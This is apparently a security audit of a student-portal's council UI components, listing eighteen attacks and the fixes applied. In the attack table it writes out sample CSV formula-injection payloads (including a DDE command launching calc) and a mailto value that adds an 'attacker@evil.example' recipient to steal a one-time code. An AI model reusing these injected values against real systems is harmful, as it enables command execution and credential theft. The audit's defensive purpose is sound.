# Audit R6 — UI: students, access codes, council accounts, issued-code sheet

Owner area: `src/components/council/StudentsPanel.tsx`,
`src/components/council/AccessCodesPanel.tsx`,
`src/components/council/CouncilAccountsPanel.tsx`,
`src/components/council/IssuedCodeSheet.tsx`,
`src/components/council/AccessIssueButtons.tsx`.

Method: line-by-line review of the five owned files against CONTRACT v2–v5.11
and the CONTEXT copies of `src/contexts/AuthContext.tsx`,
`src/services/portalApi.ts` and `src/types/portal.ts`. No file outside the
owned set was changed. Export names, props, routes, API shapes, status
codes and honest-flow messages are unchanged except for the new optional
`kind` prop on `IssuedCodeSheetProps` (backward compatible) and one new
"Done — hide codes" button in the batch result (additive only).

Attacker models used: a student with a valid session who chose their own
display name at sign-in; a code-sharing student; a curious council member
trying to reach owner-only controls; a person who hands the council a
prepared paste-list or spreadsheet; someone with brief access to an unlocked
council device.

## Attack list

| ID | Attack | Impact if it works | Fixed? | Where |
|---|---|---|---|---|
| R6-01 | CSV formula / DDE injection. A paste-list name such as `=cmd\|'/C calc'!A0`, `+2+2`, `@SUM(1+1)`, or the same after leading spaces/tabs, becomes the first cell of `student-access-codes.csv`. Council downloads the CSV and opens it in Excel/Sheets. | Formula execution or hijacked cells on a council workstation; at minimum corrupted trust in the sheet that carries every plain code. | Yes | `AccessCodesPanel.tsx`: new `csvCell()` strips control chars, removes bidi controls, left-trims, and prefixes a single quote when the first remaining character is `=`, `+`, `-`, `@` or `\|`; applied to name, email and code. Existing quote/comma/newline quoting kept via `csvEscape()`. Honest names/emails/codes are unchanged. |
| R6-02 | `mailto:` header and recipient injection. The recipient was interpolated raw: `mailto:${email}?subject=...`. An email value such as `victim@univ.edu?cc=attacker@evil.example&body=...` or one containing `%0A` Bcc text injects extra recipients/headers when staff clicks "Send by email". | The one-time code is mailed to the attacker, or a convincing fake message is sent in the council member's mail client. | Yes | `IssuedCodeSheet.tsx`: `encodeMailtoAddress()` percent-encodes `? & # % =` and structural characters (only `@` is restored), and the mail button renders only when the address matches `MAILTO_EMAIL_PATTERN`. Exotic addresses lose the button but keep Copy/WhatsApp. Normal addresses produce the identical href as before. |
| R6-03 | WhatsApp/email message line and bidi injection through the student name. A registered name containing CR/LF creates extra message lines (fake instructions, links); Unicode bidi embeddings/isolates reorder the rendered message so the email or code appears swapped. | Council sends a manipulated message to the student; phishing text rides inside a genuine council share. | Yes | All five owned files add `safeDisplayText()` (NFC, C0/C1 controls to space, bidi embeddings/isolates/marks removed, whitespace collapsed, capped at 500 code points). `IssuedCodeSheet` builds the message from sanitized name/email/title/note; `encodeURIComponent` already encoded URI delimiters for `wa.me`. Residual: ordinary words or a URL typed inside a legitimate-looking name remain, and the sheet displays the sanitized values for staff review before sending. |
| R6-04 | Clipboard fallback leaves the secret in the DOM. When `navigator.clipboard` is unavailable, a hidden textarea held the code; if `execCommand` threw, the textarea was never removed. | Plain code sits in a live DOM node readable by extensions or any later injected script, after the staff member believes copying finished. | Yes | `IssuedCodeSheet.tsx` `copyTextToClipboard()`: the fallback textarea is removed in a `finally` block on every path, and is `aria-hidden`, `tabIndex=-1`, read-only. Residual by design: the OS clipboard holds the copied secret until overwritten — automatic clearing would break the paste-into-WhatsApp workflow, so the sheet still tells staff to copy before closing. |
| R6-05 | DOM XSS and visual spoofing through names/emails/labels rendered in lists, `title` attributes, `aria-label`s, toasts and confirm dialogs. | Script execution in a staff session (then every one-time code is readable), or a council member is tricked into revoking/resetting the wrong account because a name renders reversed/overlaid. | Yes, hardened | No `dangerouslySetInnerHTML`, `innerHTML`, `eval` or user-controlled `href` exists in the five owned files; React text and attribute rendering escape markup. The remaining spoofing surface is closed by `safeDisplayText()` applied to every rendered name/email/label and to toast/aria/title strings and to the `(userId, name, email)` values handed to the activity drawer in `StudentsPanel.tsx`. Drawer internals are another owner's file (see below). |
| R6-06 | Paste-list error amplification. One 60,000-character line with a huge invalid email was embedded verbatim in the per-line error message; up to 20 errors rendered, freezing a low-end phone. | Council device UI freeze from a prepared list (self-DoS with an attacker's payload). | Yes | `AccessCodesPanel.tsx` `parseBatchPaste()`: error messages no longer embed the raw email (line numbers identify the row); rendered messages pass through `safeDisplayText()`; email validation now also rejects control/bidi characters. The existing 60,000-char paste cap, 300-code batch cap and max-height preview remain. |
| R6-07 | One-time batch codes retained and re-shown. After creation, all batch codes stayed in state and returned whenever the "Many students" tab was revisited; the mobile and desktop lists each held a DOM copy. | Shoulder-surfing, DOM scraping by an extension, or a stolen unlocked device exposes up to 300 live codes long after issuance. | Partially | `AccessCodesPanel.tsx`: a "Done — hide codes" button clears `batchResult` and copy states; the section only renders on the Many tab; unmount clears state; the single-code dialog still clears `revealed` on close and `IssuedCodeSheet` is gated by `open` with parents clearing `issued` on close. Deliberate residual: codes are not auto-cleared on tab switch, because losing them mid-copy would force regeneration of every code; they remain only on the Many tab until staff clicks hide or leaves the panel. A staff session can regenerate codes anyway, but cannot read old ones. |
| R6-08 | Double-submit duplicates and toggle races. Rapid double-click or double Enter on Create could create two codes (staff then shares an orphaned one); a double toggle computed `nextActive` twice from stale state. | Orphan live codes nobody tracked, or a code left active when staff believes it is off. | Yes | `AccessCodesPanel.tsx`: synchronous ref guards (`oneCreatingRef`, `manyCreatingRef`, `groupCreatingRef`, `toggleBusyRef`) mirror the busy states, set before the first await. `AccessIssueButtons.tsx` already had the same `busyRef` pattern — verified, unchanged in behaviour. |
| R6-09 | Stale list response resurrects a deactivated code. `loadCodes` had no sequencing: a slow refresh resolving after a create/toggle overwrote newer state, showing a dead code as active (or hiding a new one). | Staff reactivates/deactivates the wrong code, or believes a revoked code is live. | Yes | `AccessCodesPanel.tsx`: `loadRequestRef` request sequencing identical to the existing guards in `StudentsPanel` and `CouncilAccountsPanel`; stale responses and stale `loading` writes are dropped. |
| R6-10 | Role-gated controls visible to the wrong role. Curious council member opens Council accounts looking for create/remove/reset-password controls to escalate to owner. | Council account creation or password reset without owner authority (server must also refuse, contract v5.11). | Verified, no UI hole in owned files | `CouncilAccountsPanel.tsx` renders the create form, Remove buttons, reset-password buttons and the remove dialog only inside `isOwner` branches (mobile and desktop), shows council a read-only note, disables Remove for the current account, and both handlers bail out unless `isOwner`. Students/Access-codes issue buttons are council+owner by design (v5.11). Residual defence-in-depth note: `ResetCouncilPasswordButton` itself has no internal role check and is safe only because its sole call site is the owner branch above; the server-side owner check on `/api/owner/council/:id/reset-password` is the real boundary (another owner). |
| R6-11 | Wrong-recipient council creation and lingering password state. Browser autofill offered the owner's own email in the new-council form; mobile autocorrect could alter the typed password; a typed password stayed in state if the role dropped from owner to council on a shared device. | Council account created for the owner's address with a mistyped password, or a live owner-typed password inherited by the next session of the tab. | Yes | `CouncilAccountsPanel.tsx`: email field `autoComplete="off"` (was `"email"`) with capitalize/correct/spellcheck off; password field spellcheck/capitalize/correct off (`new-password` kept); email length ≤254 and control/bidi characters rejected before submit; an effect clears password and show-password state whenever `isOwner` is false; success already cleared both. The intentional show-password toggle remains. |
| R6-12 | Credential-type confusion in the issued-code sheet. The sheet decided "password vs access code" by testing whether the title contains "password"; a student named e.g. "… password …" flipped the noun, warning text and share message. | Student is told their code is a password; staff warning and message lie about what is being shared. | Yes | `IssuedCodeSheet.tsx`: new optional `kind: "code" \| "password"` prop wins when supplied; `AccessIssueButtons.tsx` passes `kind="code"` for resend/regenerate and `kind="password"` for reset. Title-substring inference remains only for other callers that do not pass `kind`. |
| R6-13 | Open redirect / link injection through share links. | Staff lands on an attacker page, or a `javascript:` href executes. | Verified / fixed via R6-02 | Owned files contain no user-controlled `href`, `window.location` target or redirect. WhatsApp uses the fixed `https://wa.me/?text=` host with `encodeURIComponent(message)` and `rel="noopener noreferrer"`; the CSV download anchor is created internally with a fixed filename and a same-origin blob URL, removed and revoked after click. |
| R6-14 | Secrets or oversized strings in logs, toasts and error panels. Server error text was rendered verbatim in dialogs/toasts. | A verbose server error (possibly containing emails or internals) is displayed, screenshotted or announces to a screen reader; a megabyte error string freezes the phone. | Yes, UI layer | No `console.*` call exists in the five owned files, and toasts never include codes/passwords (counts and names only, as before). All `errorMessage()` helpers now run messages through `safeDisplayText()` (control/bidi stripped, 500-code-point cap). `src/services/portalApi.ts` separately maps server messages (another owner's file). |
| R6-15 | Input-length DoS on the thesis phone (360px, weak CPU). Megabyte pastes into the student search or the custom-code field re-render on every keystroke. | Council UI freeze; lost work mid-issuance. | Yes | `StudentsPanel.tsx` search `maxLength={254}` (longest valid email/name fits); `AccessCodesPanel.tsx` custom-code `maxLength={128}` matching the existing 128-char validation; paste textarea already capped at 60,000 and batch preview already height-capped. Council password has no hard cap (silent truncation could mismatch the credential the owner intends to share); the email length check in R6-11 covers that field. |
| R6-16 | Revoked-student resend and group-code regenerate through the UI. Staff (or a tampered DOM) triggers resend for a revoked student, or regenerate for a shared group code. | A revoked student regains access, or the shared code every student uses is silently rotated, locking everyone out. | Verified at UI layer | `StudentsPanel.tsx` disables resend when `status === "revoked"`; `ResendStudentCodeButton` also checks `disabled` in `openConfirm` and maps the server's "Restore this student first." error to a restore hint. `AccessCodesPanel.tsx` renders `RegenerateCodeButton` only when `max_students === 1` (both layouts). DOM `disabled` is not a boundary: the 409/403 refusals must hold in `staffReissue` (another owner). |
| R6-17 | Copy-all line injection. Names/emails containing CR/LF in the copied batch text forge extra "name, email, code" lines when pasted into chat or a spreadsheet. | Fake rows persuade staff to send wrong codes, or poison a downstream sheet. | Yes | `AccessCodesPanel.tsx` `buildBatchCopyText()` now passes label, email and code through `safeDisplayText()`, so CR/LF and control/bidi characters cannot forge lines. Residual: commas inside a name still make the human-readable comma format ambiguous — pre-existing format, kept for compatibility; the CSV download is the machine-readable path. |
| R6-18 | Owner revelation through council lists. Council caller reads Students, Access codes, Council accounts or Overview looking for the hidden owner email/id. | Owner account targeted for phishing or takeover. | Verified in owned files | Owned panels render only server-returned rows and synthesize nothing; no owner email, id or name appears in any owned file. `CouncilAccountsPanel` cannot distinguish an owner row if the server wrongly returned one — exclusion is server-side (`/api/staff/council`, owner-hidden stats/activity) and is listed below for its owner. |

## Verified safe (checked, no change needed)

- No `dangerouslySetInnerHTML`, `innerHTML`, `eval`, `document.write`, or
  string-built HTML in any owned file. The only DOM construction is the
  clipboard-fallback textarea (`textarea.value` assignment) and the CSV
  download anchor, both internal.
- Clipboard writes send credentials only from explicit Copy actions
  (`revealed.code`, `created.code`, the reset password) — never names or
  whole pages — and the batch copy-all text contains only label/email/code.
- `IssuedCodeSheet` shows nothing when `open` is false (`shownCode` is
  gated), parents clear the issued credential on sheet close, and the
  single-code dialog in `AccessCodesPanel` clears `revealed` and the copied
  flag on every close path.
- Revoke (Students) and remove (Council accounts) use confirmation dialogs
  that cannot be dismissed while busy; busy state disables every row action
  in `StudentsPanel` and per-code in `AccessCodesPanel`.
- The CSV download filename is the fixed string
  `student-access-codes.csv` — no user input reaches a filename or header.
- Search and filtering are plain substring checks (no regex on user input),
  so no ReDoS surface exists in owned files.

## For another owner

- `functions/_lib/routes/staffPeople.ts` and `functions/_lib/routes/staffInsights.ts`
  (server, not in this batch's CONTEXT): confirm `/api/staff/council` never
  returns the owner row, `portal_stats`/`recent_logins` and activity/device
  reads exclude owner subjects for council callers, resend returns 409 for
  revoked students, regenerate refuses group codes with 409, reset-password
  is owner-only and revokes sessions, codes/passwords are never logged, all
  three v5.11 endpoints keep the 30/hour per-caller rate limit, the CSRF
  rule and `Cache-Control: no-store`. The UI checks above are defence in
  depth only.
- `src/services/portalApi.ts` (CONTEXT copy reviewed): the row mappers accept
  arbitrary-length strings without control/bidi/length caps and pass server
  error text through after its mapping step. Owned panels now sanitize for
  display, but every other consumer must do the same; consider capping
  string fields in the mappers (`toStudentRow`, `toAccessCodeRow`,
  `toCreatedAccessCode`, council list) at the contract maxima (name 80,
  email 254, code 128).
- `src/components/council/StudentActivityDrawer.tsx`, `ActivityPanel.tsx`,
  `OverviewPanel.tsx` (not in this batch's CONTEXT): these render the same
  names/emails/device strings and activity `detail` values. They must use
  React text rendering only (no HTML injection), strip or collapse control
  and bidi characters in `aria-label`s and headings the way
  `safeDisplayText()` does here, and keep the drawer openable only for staff
  sessions. The drawer also hosts the "Reset devices" and resend buttons.
- `src/pages/Council.tsx` (not in CONTEXT): confirm Students, Access codes,
  Activity and Alerts mount only for staff, the Council accounts tab is
  read-only for council (v3.9), and panels unmount on role loss/sign-out so
  retained state (batch codes, typed passwords) dies with the session.
- `src/pages/DocumentViewer.tsx` and `src/components/WatermarkedPdf.tsx`
  (not in CONTEXT): the `X-Watermark` name/email and `X-View-Code` header
  values flow from `getDocumentAccess` into the overlay; draw them with
  canvas `fillText`/React text only, cap their length, and never inject them
  as HTML.
- `src/contexts/AuthContext.tsx` (CONTEXT copy reviewed): role handling
  fails closed on a role-less `/api/me` payload, which is correct. One
  residual: when the server omits a user id, identity falls back to the
  account email for sequence guards — the server owner should always return
  a stable `user_id` from `/api/me` so two accounts can never share an
  identity key across an email change.
- `src/services/portalMock.ts` (not in CONTEXT): demo credentials exist in
  the bundle only when `VITE_PORTAL_MOCK=1`; confirm the production build
  never sets it. Its mock-side errors should match the real messages this
  UI now truncates ("Restore this student first."), or the restore hint in
  `AccessIssueButtons` will not appear in mock mode.
